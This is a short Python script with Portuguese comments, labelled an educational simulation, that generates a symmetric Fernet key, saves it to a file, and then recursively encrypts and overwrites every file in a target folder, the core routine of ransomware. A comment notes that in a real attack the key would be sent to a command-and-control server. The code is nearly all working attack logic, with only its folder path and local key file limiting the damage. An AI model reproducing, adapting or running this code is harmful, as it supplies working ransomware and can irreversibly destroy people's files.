import os
from cryptography.fernet import Fernet

def gerar_e_salvar_chave():
    # Gera a chave simétrica
    chave = Fernet.generate_key()
    # Salva a chave em um arquivo (em um ataque real, isso seria enviado para um servidor C2)
    with open("chave_secreta.key", "wb") as key_file:
        key_file.write(chave)
    return chave

def criptografar_pasta(nome_pasta, chave):
    fernet = Fernet(chave)
    
    # Verifica se a pasta existe para evitar erros
    if not os.path.exists(nome_pasta):
        print(f"A pasta {nome_pasta} não existe. Crie-a e coloque arquivos de teste dentro.")
        return

    # Varre a pasta de testes
    for raiz, _, arquivos in os.walk(nome_pasta):
        for arquivo in arquivos:
            caminho_completo = os.path.join(raiz, arquivo)
            
            # Lê os dados originais
            with open(caminho_completo, "rb") as f:
                dados_originais = f.read()
            
            # Criptografa os dados
            dados_criptografados = fernet.encrypt(dados_originais)
            
            # Sobrescreve o arquivo com os dados criptografados
            with open(caminho_completo, "wb") as f:
                f.write(dados_criptografados)
                
            print(f"Arquivo cifrado: {arquivo}")

if __name__ == "__main__":
    pasta_teste = "./alvo_testes"
    print("[*] Iniciando simulação educacional de criptografia...")
    chave = gerar_e_salvar_chave()
    criptografar_pasta(pasta_teste, chave)
    print("[+] Simulação concluída. Chave salva em 'chave_secreta.key'.")